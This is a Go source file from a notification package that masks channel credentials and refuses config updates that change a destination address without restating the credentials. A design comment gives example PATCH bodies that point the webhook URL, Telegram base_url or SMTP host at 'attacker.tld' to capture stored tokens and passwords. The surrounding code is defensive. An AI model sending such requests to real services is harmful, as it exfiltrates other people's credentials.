package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix marks masked values. The API returns values with this prefix instead of credentials,
// and an update that receives one keeps the stored value.
//
// A prefix is used instead of an empty string or a fixed constant so it can carry a hint (see
// MaskedValue) that tells the user which bot it is without pasting the secret again.
const MaskedPrefix = "__masked__"

// MaskedValue produces a masked value:
//
//	"__masked__"              the original is too short, no hint
//	"__masked__:…ab12cd"      with the last 6 characters as a hint
//
// Only the last 6 are shown on purpose: the identifying part of a Webhook address is at the end (WeCom
// key, Feishu bot id) and the start is the same for every bot. 6 characters cannot restore the
// credential but are enough to recognize "my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is masked (returned by the API and not changed).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with the channel's credential fields masked.
//
// An unknown kind returns an empty map instead of the original config: better a "config unavailable"
// in the UI than returning content that may hold credentials.
// Other fields are kept so the UI can show them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested values such as headers are treated as one credential: deciding per child key would
		// need rules from every channel, which is not worth it.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the target address changed but the caller said
// nothing about the credentials". For why it is returned instead of silently allowing it or dropping
// the credentials, see PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not stated explicitly
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "The destination (" + strings.Join(e.Changed, ", ") + ") changed. Fill in the credential fields again (" +
		strings.Join(e.Missing, ", ") + "): enter a new value, or leave them empty if no credential is needed. " +
		"The old credential belongs to the old address; keeping it would hand it to the new one."
}

// PrepareConfigUpdate merges a channel config and handles the security-sensitive case of a changed
// target address.
//
// It replaces the bare MergeConfig on the update path. The target address (where) and the credentials
// (as whom) are separate fields, and MergeConfig keeps the stored value of any key not mentioned. So
// anyone able to PATCH a channel could **change only the address and say nothing about the
// credentials**, and the server would send the stored ones to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → user name and password after STARTTLS
//
// This is silent, needs no redirect (so refusing cross-host redirects does not stop it), and defeats
// the purpose of masking: credentials never go back to the browser.
//
// Rule: when any destination key gets a new value, the caller must state **every** credential key
// explicitly:
//   - a new value → use it
//   - an empty string → the field no longer needs a credential (clearing still works)
//   - the masked value sent back / the key not mentioned → refused
//
// The third case is refused because a masked value means "keep the old credential", which is only
// valid for the old address. Credentials are not dropped automatically: for optional ones (webhook
// headers, email password) that would silently mean "no authentication but the API returned 200",
// harder to track down than an error.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("Channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// A non-string credential (webhook headers is an object) with a masked literal inside means the
	// caller put the "keep" sentinel in the structure. MergeConfig only recognizes a string with the
	// prefix as masked, so the object would be stored as is, with a literal "__masked__" in the
	// database and authentication failing silently. Refuse it.
	//
	// This check must come **first**: when the address did not change the function returns early, and
	// placed later it would only cover address changes.
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that really changed. A masked value means "not changed".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// The address did not change: ordinary merge (masked keeps, empty clears, anything else
		// overwrites).
		return MergeConfig(stored, incoming), nil
	}

	// The address changed: every credential key must be stated explicitly.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers refuses a masked sentinel nested in a non-string structure.
//
// Masking assumes the whole value is a string. An object such as webhook headers can only be masked
// whole (the string "__masked__") or submitted whole; a sentinel inside it cannot mean "keep" and
// would be stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("Field %s contains the mask marker %q. Leave the whole field unchanged to keep the saved value, or send a complete new value",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values. Comparing the JSON form also copes with type
// differences: the frontend sends the port as a number and the database returns a float64, which ==
// could misjudge.
//
// Empty values must be normalized first: in this config model an empty string and a missing key are
// the same state, because MergeConfig takes an empty string as clearing and deletes the key. Otherwise
// an optional destination field left empty (Telegram's base_url, where empty means the official
// address) would go like this:
//
//	created with base_url:""  →  the first save deletes the key in MergeConfig
//	→ on the second save incoming is "" and stored lacks the key: "the address changed"
//	→ the credential is masked → 400 "the target address changed, enter the credentials again"
//
// and every later save would fail until the user pasted the Bot Token again, having changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is empty.
// It must agree with MergeConfig (strings.TrimSpace(s) == ""), otherwise one would delete a value the
// other considers set.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming over stored, to update a channel config.
//
// Rules:
//   - masked value in incoming → keep the stored value (the user did not change it)
//   - empty string in incoming → explicit clear, the key is deleted
//   - any other key → overwritten with incoming
//   - keys in stored but not in incoming → kept (partial update)
//
// An empty string counts as clearing because the user has no other way in the UI to remove a field set
// by mistake.
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked = not changed, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
